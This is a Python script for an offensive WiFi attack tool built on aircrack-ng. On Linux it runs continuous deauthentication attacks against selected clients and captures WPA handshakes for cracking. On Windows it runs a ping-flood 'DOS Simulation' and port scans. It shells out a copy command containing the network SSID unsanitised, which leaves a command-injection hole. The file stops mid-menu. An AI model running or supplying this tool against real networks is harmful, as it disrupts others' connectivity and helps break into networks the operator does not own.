#!/usr/bin/env python3
"""
Cross-Platform WiFi Scanner & Security Tool
Works on both Windows and Kali Linux with platform-specific optimizations
Version: 8.0 - Complete Cross-Platform Support
"""

import os
import sys
import subprocess
import time
import platform
import socket
import threading
import json
import re
from datetime import datetime
from pathlib import Path
from typing import List, Dict, Optional

class CrossPlatformWiFiTool:
    def __init__(self):
        # Target information
        self.target_bssid = None
        self.target_channel = None
        self.target_client = None
        self.target_ssid = None
        self.target_ip = None
        self.target_mac = None
        
        # Interface information
        self.wireless_interface = None
        self.monitor_interface = None
        
        # System info
        self.os_type = platform.system().lower()
        self.is_admin = False
        self.scan_process = None
        self.scanning = False
        
        # Scan results
        self.wifi_networks = []
        self.connected_clients = []
        
        # Colors for terminal (Linux only)
        self.colors = {
            'red': '\033[91m' if self.os_type == 'linux' else '',
            'green': '\033[92m' if self.os_type == 'linux' else '',
            'yellow': '\033[93m' if self.os_type == 'linux' else '',
            'blue': '\033[94m' if self.os_type == 'linux' else '',
            'magenta': '\033[95m' if self.os_type == 'linux' else '',
            'cyan': '\033[96m' if self.os_type == 'linux' else '',
            'bold': '\033[1m' if self.os_type == 'linux' else '',
            'reset': '\033[0m' if self.os_type == 'linux' else ''
        }
        
        # Get network info
        self.get_network_info()
        self.check_privileges()
        
    def print_colored(self, text, color='white'):
        """Print colored text (works on both OS)"""
        if self.os_type == 'linux' and color in self.colors:
            print(f"{self.colors[color]}{text}{self.colors['reset']}")
        else:
            print(text)
    
    def clear_screen(self):
        """Clear terminal screen"""
        os.system('cls' if self.os_type == 'windows' else 'clear')
    
    def get_network_info(self):
        """Get current network information"""
        try:
            hostname = socket.gethostname()
            self.local_ip = socket.gethostbyname(hostname)
            
            if '.' in self.local_ip:
                ip_parts = self.local_ip.split('.')
                self.subnet = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}"
        except:
            self.local_ip = "Unknown"
            self.subnet = "Unknown"
    
    def check_privileges(self):
        """Check if running with appropriate privileges"""
        if self.os_type == 'windows':
            try:
                import ctypes
                self.is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
                if not self.is_admin:
                    self.print_colored("[!] Not running as Administrator", 'yellow')
                    self.print_colored("[*] Some features may be limited", 'yellow')
            except:
                self.is_admin = False
        else:  # Linux
            try:
                self.is_admin = os.geteuid() == 0
                if not self.is_admin:
                    self.print_colored("[!] Not running as root", 'yellow')
                    self.print_colored("[*] Some features require root privileges", 'yellow')
            except:
                self.is_admin = False
    
    def print_banner(self):
        """Display tool banner"""
        self.clear_screen()
        
        print(f"""
{self.colors['bold']}{self.colors['cyan']}
╔═══════════════════════════════════════════════════════════════════════════╗
║         Cross-Platform WiFi Security Tool - Version 8.0                   ║
║                      OS: {self.os_type.upper():<10}                       ║
║                      Your IP: {self.local_ip:<15}                         ║
║                      Subnet: {self.subnet:<15}                            ║
║                      Admin: {'Yes' if self.is_admin else 'No':<3}                                    ║
║                                                                           ║
╚═══════════════════════════════════════════════════════════════════════════╝
{self.colors['reset']}
        """)
    
    # ==================== WINDOWS FUNCTIONS ====================
    
    def scan_wifi_windows(self):
        """Scan for WiFi networks on Windows"""
        print(f"\n{self.colors['bold']}SCANNING FOR WIFI NETWORKS (Windows){self.colors['reset']}")
        print("="*70)
        
        try:
            # Get all visible networks
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'], 
                                  capture_output=True, text=True)
            
            networks = []
            current_network = None
            
            for line in result.stdout.split('\n'):
                line = line.strip()
                
                # SSID detection
                if 'SSID' in line and ':' in line and 'BSSID' not in line:
                    if current_network:
                        networks.append(current_network)
                    current_network = {
                        'ssid': line.split(':')[-1].strip(),
                        'bssids': []
                    }
                
                # BSSID detection
                elif 'BSSID' in line and ':' in line and current_network:
                    bssid = line.split(':')[-1].strip()
                    current_bssid = {'bssid': bssid}
                    
                # Channel detection
                elif 'Channel' in line and ':' in line and current_network:
                    channel = line.split(':')[-1].strip()
                    if 'current_bssid' in locals():
                        current_bssid['channel'] = channel
                        
                # Signal detection
                elif 'Signal' in line and ':' in line and current_network:
                    signal = line.split(':')[-1].strip()
                    if 'current_bssid' in locals():
                        current_bssid['signal'] = signal
                        current_network['bssids'].append(current_bssid)
            
            if current_network:
                networks.append(current_network)
            
            if networks:
                self.wifi_networks = networks
                self.display_wifi_networks_windows(networks)
                return networks
            else:
                self.print_colored("[!] No networks found. Make sure WiFi is enabled.", 'red')
                
        except Exception as e:
            self.print_colored(f"[!] Error: {e}", 'red')
        
        return []
    
    def display_wifi_networks_windows(self, networks):
        """Display WiFi networks on Windows"""
        print(f"\n{self.colors['bold']}{self.colors['green']}[+] Active WiFi Networks Found:{self.colors['reset']}")
        print("="*100)
        
        print(f"{self.colors['bold']}{'No.':<5} {'SSID':<30} {'BSSID':<20} {'Channel':<8} {'Signal':<10}{self.colors['reset']}")
        print("-"*100)
        
        counter = 1
        for network in networks[:30]:
            if network['bssids']:
                bssid_info = network['bssids'][0]
                signal_color = 'green' if int(bssid_info.get('signal', '0').replace('%', '')) > 70 else 'yellow'
                print(f"{self.colors[signal_color]}{counter:<5} {network['ssid'][:30]:<30} {bssid_info.get('bssid', 'N/A'):<20} {bssid_info.get('channel', 'N/A'):<8} {bssid_info.get('signal', 'N/A'):<10}{self.colors['reset']}")
                counter += 1
        
        print("="*100)
        return True
    
    def scan_clients_windows(self):
        """Scan for connected clients on Windows"""
        print(f"\n{self.colors['bold']}SCANNING FOR CONNECTED CLIENTS (Windows){self.colors['reset']}")
        print("="*70)
        print(f"[*] Scanning subnet: {self.subnet}.0/24")
        
        clients = []
        
        # Get ARP table
        try:
            result = subprocess.run(['arp', '-a'], capture_output=True, text=True)
            for line in result.stdout.split('\n'):
                if self.subnet in line and 'dynamic' in line.lower():
                    parts = line.split()
                    if len(parts) >= 2:
                        ip = parts[0]
                        mac = parts[1].replace('-', ':')
                        
                        if ip != self.local_ip:
                            try:
                                hostname = socket.gethostbyaddr(ip)[0]
                            except:
                                hostname = ip
                            
                            clients.append({
                                'ip': ip,
                                'mac': mac,
                                'hostname': hostname,
                                'vendor': self.get_mac_vendor(mac)
                            })
        except:
            pass
        
        # Ping sweep for more devices
        print("[*] Performing ping sweep...")
        for i in range(1, 255):
            ip = f"{self.subnet}.{i}"
            if i % 20 == 0:
                print(f"    Scanning {i}/254...", end='\r')
            
            result = subprocess.run(['ping', '-n', '1', '-w', '200', ip], 
                                  capture_output=True,
                                  creationflags=subprocess.CREATE_NO_WINDOW if hasattr(subprocess, 'CREATE_NO_WINDOW') else 0)
            
            if result.returncode == 0 and not any(c['ip'] == ip for c in clients):
                try:
                    hostname = socket.gethostbyaddr(ip)[0]
                except:
                    hostname = ip
                
                clients.append({
                    'ip': ip,
                    'mac': 'Unknown',
                    'hostname': hostname,
                    'vendor': 'Unknown'
                })
        
        print("\n" + " "*50)
        
        if clients:
            self.connected_clients = clients
            self.display_clients(clients)
            return clients
        else:
            self.print_colored("[!] No other clients found", 'red')
            return []
    
    # ==================== LINUX FUNCTIONS ====================
    
    def get_wireless_interfaces_linux(self):
        """Get wireless interfaces on Linux"""
        interfaces = []
        try:
            result = subprocess.run(['iwconfig'], capture_output=True, text=True, stderr=subprocess.DEVNULL)
            for line in result.stdout.split('\n'):
                if 'IEEE 802.11' in line:
                    iface = line.split()[0]
                    if 'mon' not in iface:
                        interfaces.append(iface)
        except:
            pass
        return interfaces
    
    def enable_monitor_mode_linux(self, interface):
        """Enable monitor mode on Linux"""
        self.print_colored(f"[*] Enabling monitor mode on {interface}...", 'yellow')
        
        # Kill conflicting processes
        subprocess.run(['sudo', 'airmon-ng', 'check', 'kill'], capture_output=True)
        
        # Start monitor mode
        subprocess.run(['sudo', 'airmon-ng', 'start', interface], capture_output=True)
        self.monitor_interface = f"{interface}mon"
        
        time.sleep(2)
        self.print_colored(f"[+] Monitor mode enabled on {self.monitor_interface}", 'green')
        return self.monitor_interface
    
    def disable_monitor_mode_linux(self):
        """Disable monitor mode on Linux"""
        if self.monitor_interface:
            self.print_colored(f"[*] Disabling monitor mode...", 'yellow')
            subprocess.run(['sudo', 'airmon-ng', 'stop', self.monitor_interface], capture_output=True)
            subprocess.run(['sudo', 'systemctl', 'restart', 'NetworkManager'], capture_output=True)
            self.print_colored("[+] Cleanup complete", 'green')
    
    def scan_wifi_linux_live(self, interface):
        """Live WiFi scan on Linux (airodump-ng style)"""
        self.clear_screen()
        
        print(f"""
{self.colors['bold']}{self.colors['cyan']}
╔════════════════════════════════════════════════════════════════════════════╗
║                    LIVE WIFI NETWORK SCANNER                              ║
║                    Interface: {interface}                                  ║
║                    Press Ctrl+C to stop scanning                          ║
╚════════════════════════════════════════════════════════════════════════════╝
{self.colors['reset']}
        """)
        
        try:
            cmd = ['sudo', 'airodump-ng', '--band', 'abg', interface]
            self.scan_process = subprocess.Popen(cmd)
            self.scan_process.wait()
        except KeyboardInterrupt:
            self.scan_process.terminate()
            print("\n")
            self.print_colored("[*] Scan stopped", 'yellow')
            time.sleep(2)
    
    def scan_wifi_linux_timed(self, interface, duration=30):
        """Timed WiFi scan on Linux"""
        self.clear_screen()
        
        print(f"""
{self.colors['bold']}{self.colors['cyan']}
╔════════════════════════════════════════════════════════════════════════════╗
║                    SCANNING WIFI NETWORKS                                 ║
║                    Duration: {duration} seconds                                    ║
╚════════════════════════════════════════════════════════════════════════════╝
{self.colors['reset']}
        """)
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        output_file = f"/tmp/wifi_scan_{timestamp}"
        
        try:
            cmd = ['sudo', 'airodump-ng', '--write', output_file, '--output-format', 'csv', interface]
            self.scan_process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
            # Show progress
            for i in range(duration):
                print(f"\r[*] Scanning... {i+1}/{duration} seconds", end='', flush=True)
                time.sleep(1)
            
            print("\n")
            self.scan_process.terminate()
            time.sleep(2)
            
            # Parse results
            networks = self.parse_airodump_networks(f"{output_file}-01.csv")
            
            # Cleanup
            for file in Path('/tmp').glob(f"wifi_scan_{timestamp}*"):
                try:
                    file.unlink()
                except:
                    pass
            
            return networks
            
        except Exception as e:
            self.print_colored(f"[!] Error: {e}", 'red')
            return []
    
    def parse_airodump_networks(self, csv_file):
        """Parse airodump CSV for networks"""
        networks = []
        if not os.path.exists(csv_file):
            return networks
        
        try:
            with open(csv_file, 'r') as f:
                lines = f.readlines()
            
            for line in lines:
                if line.startswith(',') or 'BSSID' in line or not line.strip():
                    continue
                
                parts = line.strip().split(',')
                if len(parts) >= 15 and ':' in parts[0]:
                    networks.append({
                        'bssid': parts[0].strip(),
                        'channel': parts[3].strip() if len(parts) > 3 else 'N/A',
                        'encryption': parts[5].strip() if len(parts) > 5 else 'N/A',
                        'power': parts[8].strip() if len(parts) > 8 else 'N/A',
                        'ssid': parts[13].strip() if len(parts) > 13 else 'Hidden'
                    })
        except:
            pass
        
        return networks
    
    def scan_clients_linux_live(self, bssid, channel, interface):
        """Live client scan on Linux"""
        self.clear_screen()
        
        print(f"""
{self.colors['bold']}{self.colors['cyan']}
╔════════════════════════════════════════════════════════════════════════════╗
║                    SCANNING FOR CLIENTS                                   ║
║                    Target: {bssid}                                   ║
║                    Channel: {channel}                                         ║
║                    Press Ctrl+C to stop scanning                          ║
╚════════════════════════════════════════════════════════════════════════════╝
{self.colors['reset']}
        """)
        
        try:
            cmd = ['sudo', 'airodump-ng', '--bssid', bssid, '--channel', channel, interface]
            self.scan_process = subprocess.Popen(cmd)
            self.scan_process.wait()
        except KeyboardInterrupt:
            self.scan_process.terminate()
            print("\n")
            self.print_colored("[*] Scan stopped", 'yellow')
            time.sleep(2)
    
    def scan_clients_linux_timed(self, bssid, channel, interface, duration=30):
        """Timed client scan on Linux"""
        self.clear_screen()
        
        print(f"""
{self.colors['bold']}{self.colors['cyan']}
╔════════════════════════════════════════════════════════════════════════════╗
║                    SCANNING FOR CLIENTS                                   ║
║                    Target: {bssid}                                   ║
║                    Channel: {channel}                                         ║
║                    Duration: {duration} seconds                                    ║
╚════════════════════════════════════════════════════════════════════════════╝
{self.colors['reset']}
        """)
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        output_file = f"/tmp/client_scan_{timestamp}"
        
        try:
            cmd = [
                'sudo', 'airodump-ng', '--bssid', bssid,
                '--channel', channel, '--write', output_file,
                '--output-format', 'csv', interface
            ]
            
            self.scan_process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
            for i in range(duration):
                print(f"\r[*] Scanning for clients... {i+1}/{duration} seconds", end='', flush=True)
                time.sleep(1)
            
            print("\n")
            self.scan_process.terminate()
            time.sleep(2)
            
            clients = self.parse_client_results(f"{output_file}-01.csv")
            
            # Cleanup
            for file in Path('/tmp').glob(f"client_scan_{timestamp}*"):
                try:
                    file.unlink()
                except:
                    pass
            
            return clients
            
        except Exception as e:
            self.print_colored(f"[!] Error: {e}", 'red')
            return []
    
    def parse_client_results(self, csv_file):
        """Parse client results from CSV"""
        clients = []
        if not os.path.exists(csv_file):
            return clients
        
        try:
            with open(csv_file, 'r') as f:
                lines = f.readlines()
            
            client_section = False
            for line in lines:
                if 'Station MAC' in line:
                    client_section = True
                    continue
                
                if client_section and line.strip() and not line.startswith(','):
                    parts = line.strip().split(',')
                    if len(parts) >= 6:
                        mac = parts[0].strip()
                        if mac and len(mac) == 17:
                            clients.append({
                                'mac': mac,
                                'power': parts[3].strip() if len(parts) > 3 else 'N/A',
                                'packets': parts[4].strip() if len(parts) > 4 else 'N/A',
                                'vendor': self.get_mac_vendor(mac)
                            })
        except:
            pass
        
        return clients
    
    def deauth_attack_linux(self):
        """Perform deauth attack on Linux"""
        if not self.target_bssid or not self.target_client:
            self.print_colored("[!] Target BSSID or client not selected", 'red')
            return
        
        self.clear_screen()
        
        print(f"""
{self.colors['bold']}{self.colors['red']}
╔════════════════════════════════════════════════════════════════════════════╗
║                    DEAUTHENTICATION ATTACK                                ║
║                    Target Network: {self.target_ssid}                     ║
║                    Target Client: {self.target_client}                    ║
║                    Press Ctrl+C to stop attack                            ║
╚════════════════════════════════════════════════════════════════════════════╝
{self.colors['reset']}
        """)
        
        try:
            cmd = [
                'sudo', 'aireplay-ng', '--deauth', '0', '-a', self.target_bssid,
                '-c', self.target_client, self.monitor_interface
            ]
            
            self.print_colored("[*] Sending deauth packets...", 'yellow')
            process = subprocess.Popen(cmd)
            process.wait()
            
        except KeyboardInterrupt:
            process.terminate()
            print("\n")
            self.print_colored("[+] Attack stopped", 'green')
            time.sleep(2)
    
    def capture_handshake_linux(self):
        """Capture WPA handshake on Linux"""
        if not self.target_bssid or not self.target_channel:
            self.print_colored("[!] Target network not selected", 'red')
            return
        
        self.clear_screen()
        
        print(f"""
{self.colors['bold']}{self.colors['cyan']}
╔════════════════════════════════════════════════════════════════════════════╗
║                    CAPTURING WPA HANDSHAKE                                 ║
║                    Target Network: {self.target_ssid}                     ║
║                    BSSID: {self.target_bssid}                             ║
║                    Channel: {self.target_channel}                         ║
╚════════════════════════════════════════════════════════════════════════════╝
{self.colors['reset']}
        """)
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        output_file = f"/tmp/handshake_{self.target_bssid.replace(':', '')}_{timestamp}"
        
        try:
            # Start capture
            dump_cmd = [
                'sudo', 'airodump-ng', '--bssid', self.target_bssid,
                '--channel', self.target_channel, '--write', output_file,
                self.monitor_interface
            ]
            
            self.print_colored("[*] Starting capture...", 'yellow')
            dump_process = subprocess.Popen(dump_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(5)
            
            # Send deauth to force handshake
            self.print_colored("[*] Sending deauth packets to force handshake...", 'yellow')
            deauth_cmd = ['sudo', 'aireplay-ng', '--deauth', '5', '-a', self.target_bssid, self.monitor_interface]
            subprocess.run(deauth_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
            self.print_colored("[*] Waiting for handshake (30 seconds)...", 'yellow')
            for i in range(30):
                print(f"\r[*] Waiting... {i+1}/30 seconds", end='', flush=True)
                time.sleep(1)
            
            print("\n")
            dump_process.terminate()
            
            # Check for handshake
            cap_file = f"{output_file}-01.cap"
            if os.path.exists(cap_file):
                result = subprocess.run(['sudo', 'aircrack-ng', cap_file], 
                                      capture_output=True, text=True)
                if 'WPA handshake' in result.stdout:
                    self.print_colored(f"\n[+] Handshake captured successfully!", 'green')
                    self.print_colored(f"[+] File: {cap_file}", 'green')
                    
                    # Copy to current directory
                    dest_file = f"handshake_{self.target_ssid}_{timestamp}.cap"
                    os.system(f"cp {cap_file} {dest_file}")
                    self.print_colored(f"[+] Copied to: {dest_file}", 'green')
                else:
                    self.print_colored("[!] No handshake captured", 'red')
            else:
                self.print_colored("[!] Capture file not found", 'red')
            
            time.sleep(3)
            
        except Exception as e:
            self.print_colored(f"[!] Error: {e}", 'red')
    
    # ==================== COMMON FUNCTIONS ====================
    
    def display_networks(self, networks):
        """Display networks in table format (cross-platform)"""
        if not networks:
            self.print_colored("[!] No networks found", 'red')
            return False
        
        print(f"\n{self.colors['bold']}{self.colors['green']}[+] Discovered Networks:{self.colors['reset']}")
        print("="*100)
        
        if self.os_type == 'linux':
            print(f"{self.colors['bold']}{'No.':<5} {'BSSID':<20} {'Channel':<8} {'Power':<8} {'Encryption':<15} {'SSID':<30}{self.colors['reset']}")
            print("-"*100)
            
            for i, network in enumerate(networks[:30], 1):
                power_color = 'green' if int(network['power']) > -50 else 'yellow' if int(network['power']) > -70 else 'red'
                print(f"{self.colors[power_color]}{i:<5} {network['bssid']:<20} {network['channel']:<8} {network['power']:<8} {network['encryption']:<15} {network['ssid'][:30]:<30}{self.colors['reset']}")
        else:
            print(f"{self.colors['bold']}{'No.':<5} {'SSID':<30} {'BSSID':<20} {'Channel':<8} {'Signal':<10}{self.colors['reset']}")
            print("-"*100)
            
            for i, network in enumerate(networks[:30], 1):
                if network.get('bssids'):
                    bssid_info = network['bssids'][0]
                    signal_color = 'green' if int(bssid_info.get('signal', '0').replace('%', '')) > 70 else 'yellow'
                    print(f"{self.colors[signal_color]}{i:<5} {network['ssid'][:30]:<30} {bssid_info.get('bssid', 'N/A'):<20} {bssid_info.get('channel', 'N/A'):<8} {bssid_info.get('signal', 'N/A'):<10}{self.colors['reset']}")
        
        print("="*100)
        return True
    
    def display_clients(self, clients):
        """Display clients in table format (cross-platform)"""
        if not clients:
            self.print_colored("[!] No clients found", 'red')
            return False
        
        print(f"\n{self.colors['bold']}{self.colors['green']}[+] Connected Clients:{self.colors['reset']}")
        print("="*80)
        
        print(f"{self.colors['bold']}{'No.':<5} {'IP/MAC Address':<25} {'Power':<8} {'Vendor/Hostname':<30}{self.colors['reset']}")
        print("-"*80)
        
        for i, client in enumerate(clients, 1):
            identifier = client.get('ip', client.get('mac', 'Unknown'))
            power = client.get('power', client.get('packets', 'N/A'))
            vendor = client.get('vendor', client.get('hostname', 'Unknown'))
            
            print(f"{i:<5} {identifier:<25} {power:<8} {vendor:<30}")
        
        print("="*80)
        return True
    
    def select_network(self, networks):
        """Interactive network selection"""
        if not networks:
            return None
        
        while True:
            try:
                choice = input(f"\n{self.colors['yellow']}[*] Select network number (or 0 to cancel): {self.colors['reset']}")
                idx = int(choice) - 1
                
                if idx == -1:
                    return None
                
                if 0 <= idx < len(networks):
                    if self.os_type == 'linux':
                        network = networks[idx]
                        self.target_bssid = network['bssid']
                        self.target_channel = network['channel']
                        self.target_ssid = network['ssid']
                    else:
                        network = networks[idx]
                        self.target_ssid = network['ssid']
                        if network.get('bssids'):
                            self.target_bssid = network['bssids'][0].get('bssid', 'Unknown')
                            self.target_channel = network['bssids'][0].get('channel', 'Unknown')
                    
                    print(f"\n{self.colors['green']}[+] Target selected:{self.colors['reset']}")
                    print(f"    SSID: {self.target_ssid}")
                    print(f"    BSSID: {self.target_bssid}")
                    print(f"    Channel: {self.target_channel}")
                    return network
                else:
                    self.print_colored("[!] Invalid selection", 'red')
            except ValueError:
                self.print_colored("[!] Please enter a number", 'red')
            except KeyboardInterrupt:
                return None
    
    def select_client(self, clients):
        """Interactive client selection"""
        if not clients:
            return None
        
        while True:
            try:
                choice = input(f"\n{self.colors['yellow']}[*] Select client number (or 0 to cancel): {self.colors['reset']}")
                idx = int(choice) - 1
                
                if idx == -1:
                    return None
                
                if 0 <= idx < len(clients):
                    client = clients[idx]
                    self.target_client = client.get('mac', client.get('ip', 'Unknown'))
                    
                    print(f"\n{self.colors['green']}[+] Target client selected:{self.colors['reset']}")
                    print(f"    {self.target_client}")
                    return client
                else:
                    self.print_colored("[!] Invalid selection", 'red')
            except ValueError:
                self.print_colored("[!] Please enter a number", 'red')
            except KeyboardInterrupt:
                return None
    
    def get_mac_vendor(self, mac):
        """Get vendor from MAC address"""
        vendors = {
            '00:11:22': 'Cisco', '00:14:22': 'Dell', '00:1A:2B': 'Intel',
            '00:1E:37': 'Apple', '00:23:12': 'Samsung', '00:24:6C': 'HP',
            '00:26:5E': 'Google', '00:50:56': 'VMware', '08:00:27': 'VirtualBox',
            'AC:BC:32': 'TP-Link', 'B8:27:EB': 'Raspberry Pi', '00:0C:29': 'VMware'
        }
        
        if mac and len(mac) >= 8:
            mac_prefix = mac[:8].upper()
            return vendors.get(mac_prefix, 'Unknown')
        return 'Unknown'
    
    def port_scan(self, target_ip):
        """Scan common ports on target"""
        print(f"\n{self.colors['bold']}[*] Scanning ports on {target_ip}{self.colors['reset']}")
        
        common_ports = {
            21: 'FTP', 22: 'SSH', 23: 'Telnet', 25: 'SMTP', 53: 'DNS',
            80: 'HTTP', 443: 'HTTPS', 445: 'SMB', 3389: 'RDP', 8080: 'HTTP-Proxy'
        }
        
        open_ports = []
        for port, service in common_ports.items():
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((target_ip, port))
            if result == 0:
                open_ports.append({'port': port, 'service': service})
                print(f"  ✓ Port {port} ({service}) - OPEN")
            sock.close()
        
        return open_ports
    
    def continuous_ping(self, target_ip):
        """Continuous ping flood simulation"""
        print(f"\n{self.colors['bold']}[*] Starting ping flood on {target_ip}{self.colors['reset']}")
        print("[*] Press Ctrl+C to stop")
        
        try:
            count = 0
            while True:
                if self.os_type == 'windows':
                    subprocess.run(['ping', '-n', '1', '-w', '100', target_ip],
                                  capture_output=True,
                                  creationflags=subprocess.CREATE_NO_WINDOW if hasattr(subprocess, 'CREATE_NO_WINDOW') else 0)
                else:
                    subprocess.run(['ping', '-c', '1', '-W', '1', target_ip],
                                  capture_output=True)
                count += 1
                if count % 10 == 0:
                    print(f"[*] Packets sent: {count}")
                time.sleep(0.01)
        except KeyboardInterrupt:
            print(f"\n[+] Attack stopped. Total packets: {count}")
    
    # ==================== MAIN MENU ====================
    
    def main_menu(self):
        """Main menu - platform specific"""
        while True:
            self.print_banner()
            
            print(f"{self.colors['bold']}MAIN MENU{self.colors['reset']}")
            print("="*60)
            
            if self.os_type == 'linux':
                print("1. 🔍 Select Wireless Interface")
                print("2. 📡 Live Network Scan (airodump-ng style)")
                print("3. 📊 Timed Network Scan (30 sec)")
                print("4. 👥 Scan for Clients on Network")
                print("5. ⚔️  Attack Menu")
                print("6. 🧹 Cleanup & Exit")
            else:  # Windows
                print("1. 🔍 Scan WiFi Networks (netsh)")
                print("2. 👥 Scan Connected Clients on My Network")

                print("4. 🚪 Exit")
            
            print("="*60)
            
            if self.target_ssid:
                print(f"\n{self.colors['green']}🎯 Target Network: {self.target_ssid}{self.colors['reset']}")
            if self.target_client:
                print(f"{self.colors['green']}🎯 Target Client: {self.target_client}{self.colors['reset']}")
            
            try:
                choice = input(f"\n{self.colors['yellow']}[*] Select option: {self.colors['reset']}").strip()
                
                if self.os_type == 'linux':
                    if choice == '1':
                        interfaces = self.get_wireless_interfaces_linux()
                        if not interfaces:
                            self.print_colored("[!] No wireless interfaces found!", 'red')
                            time.sleep(2)
                            continue
                        
                        print(f"\n{self.colors['bold']}Available interfaces:{self.colors['reset']}")
                        for i, iface in enumerate(interfaces, 1):
                            print(f"  {i}. {iface}")
                        
                        try:
                            iface_choice = int(input(f"\n{self.colors['yellow']}[*] Select: {self.colors['reset']}")) - 1
                            if 0 <= iface_choice < len(interfaces):
                                self.wireless_interface = interfaces[iface_choice]
                                self.enable_monitor_mode_linux(self.wireless_interface)
                        except:
                            pass
                    
                    elif choice == '2':
                        if not self.monitor_interface:
                            self.print_colored("[!] Please select interface first", 'red')
                            time.sleep(2)
                            continue
                        self.scan_wifi_linux_live(self.monitor_interface)
                    
                    elif choice == '3':
                        if not self.monitor_interface:
                            self.print_colored("[!] Please select interface first", 'red')
                            time.sleep(2)
                            continue
                        networks = self.scan_wifi_linux_timed(self.monitor_interface, 30)
                        if self.display_networks(networks):
                            self.select_network(networks)
                        input(f"\n{self.colors['yellow']}[*] Press Enter to continue...{self.colors['reset']}")
                    
                    elif choice == '4':
                        if not self.target_bssid:
                            self.print_colored("[!] Please select a target network first", 'red')
                            time.sleep(2)
                            continue
                        
                        print(f"\n{self.colors['yellow']}[?] Scan type:{self.colors['reset']}")
                        print("1. Live scan (airodump-ng style)")
                        print("2. Timed scan (30 seconds)")
                        sub_choice = input(f"{self.colors['yellow']}[*] Select: {self.colors['reset']}")
                        
                        if sub_choice == '1':
                            self.scan_clients_linux_live(self.target_bssid, self.target_channel, self.monitor_interface)
                        else:
                            clients = self.scan_clients_linux_timed(self.target_bssid, self.target_channel, self.monitor_interface, 30)
                            if self.display_clients(clients):
                                self.select_client(clients)
                            input(f"\n{self.colors['yellow']}[*] Press Enter to continue...{self.colors['reset']}")
                    
                    elif choice == '5':
                        if not self.target_bssid:
                            self.print_colored("[!] Please select a target network first", 'red')
                            time.sleep(2)
                            continue
                        self.attack_menu_linux()
                    
                    elif choice == '6':
                        self.disable_monitor_mode_linux()
                        self.print_colored("[+] Goodbye!", 'green')
                        sys.exit(0)
                
                else:  # Windows
                    if choice == '1':
                        networks = self.scan_wifi_windows()
                        if networks:
                            self.display_networks(networks)
                            self.select_network(networks)
                        input(f"\n{self.colors['yellow']}[*] Press Enter to continue...{self.colors['reset']}")
                    
                    elif choice == '2':
                        clients = self.scan_clients_windows()
                        if clients:
                            self.display_clients(clients)
                            select = input(f"\n{self.colors['yellow']}[?] Select a target? (y/n): {self.colors['reset']}")
                            if select.lower() == 'y':
                                self.select_client(clients)
                        input(f"\n{self.colors['yellow']}[*] Press Enter to continue...{self.colors['reset']}")
                    
                    elif choice == '3':
                        if not self.target_ip and not self.target_client:
                            self.print_colored("[!] No target selected. Please scan for clients first.", 'red')
                            time.sleep(2)
                            continue
                        self.attack_menu_windows()
                    
                    elif choice == '4':
                        self.print_colored("[+] Goodbye!", 'green')
                        sys.exit(0)
                
                    else:
                        self.print_colored("[!] Invalid option", 'red')
                    time.sleep(1)
                    
            except KeyboardInterrupt:
                if self.os_type == 'linux':
                    self.disable_monitor_mode_linux()
                self.print_colored("\n[+] Goodbye!", 'green')
                sys.exit(0)
            except Exception as e:
                self.print_colored(f"[!] Error: {e}", 'red')
                time.sleep(2)
    
    def attack_menu_linux(self):
        """Attack menu for Linux"""
        while True:
            self.clear_screen()
            self.print_banner()
            
            print(f"""
{self.colors['bold']}{self.colors['red']}ATTACK MENU{self.colors['reset']}
{"="*60}
Target: {self.target_ssid} ({self.target_bssid})
Channel: {self.target_channel}
Client: {self.target_client or 'Not selected'}
{"="*60}
1. 📡 Deauth Attack (Disconnect Client)
2. 🔑 Capture WPA Handshake
3. 👥 Scan for Clients
4. 🎯 Select Different Client
5. 🔙 Return to Main Menu
{"="*60}
            """)
            
            try:
                choice = input(f"{self.colors['yellow']}[*] Select: {self.colors['reset']}").strip()
                
                if choice == '1':
                    if not self.target_client:
                        self.print_colored("[!] No client selected. Scanning...", 'yellow')
                        clients = self.scan_clients_linux_timed(self.target_bssid, self.target_channel, self.monitor_interface, 20)
                        if clients:
                            self.display_clients(clients)
                            self.select_client(clients)
                    
                    if self.target_client:
                        self.deauth_attack_linux()
                    else:
                        self.print_colored("[!] No client selected", 'red')
                
                elif choice == '2':
                    self.capture_handshake_linux()
                
                elif choice == '3':
                    clients = self.scan_clients_linux_timed(self.target_bssid, self.target_channel, self.monitor_interface, 30)
                    if clients:
                        self.display_clients(clients)
                        self.select_client(clients)
                    input(f"\n{self.colors['yellow']}[*] Press Enter...{self.colors['reset']}")
                
                elif choice == '4':
                    clients = self.scan_clients_linux_timed(self.target_bssid, self.target_channel, self.monitor_interface, 20)
                    if clients:
                        self.display_clients(clients)
                        self.select_client(clients)
                
                elif choice == '5':
                    break
                
            except Exception as e:
                self.print_colored(f"[!] Error: {e}", 'red')
                time.sleep(2)
    
    def attack_menu_windows(self):
        """Attack menu for Windows"""
        while True:
            self.clear_screen()
            self.print_banner()
            
            print(f"""
{self.colors['bold']}{self.colors['red']}ATTACK MENU (Windows){self.colors['reset']}
{"="*60}
Target: {self.target_ip or self.target_client}
{"="*60}
1. 💣 DOS Simulation (Ping Flood)
2. 🔍 Detailed Port Scan
3. 📡 Network Statistics
4. 🖥️  OS Detection
5. 🔙 Return to Main Menu
{"="*60}
            """)
            
            try:
                choice = input(f"{self.colors['yellow']}[*] Select: {self.colors['reset']}").strip()
                
                if choice == '1':
                    if not self.target_ip:
                        ip = input("[*] Enter target IP: ")
                        if ip:
                            self.target_ip = ip
                    if self.target_ip:
                        self.continuous_ping(self.target_ip)
                
                elif choice == '2':
                    if not self.target_ip:
                        ip = input("[*] Enter target IP: ")
                        if ip:
                            self.target_ip = ip
                    if self.target_ip:
                        self.port_scan(self.target_ip)
                
                elif choice == '3':
                    self.show_network_stats()
                
                elif choice == '4':
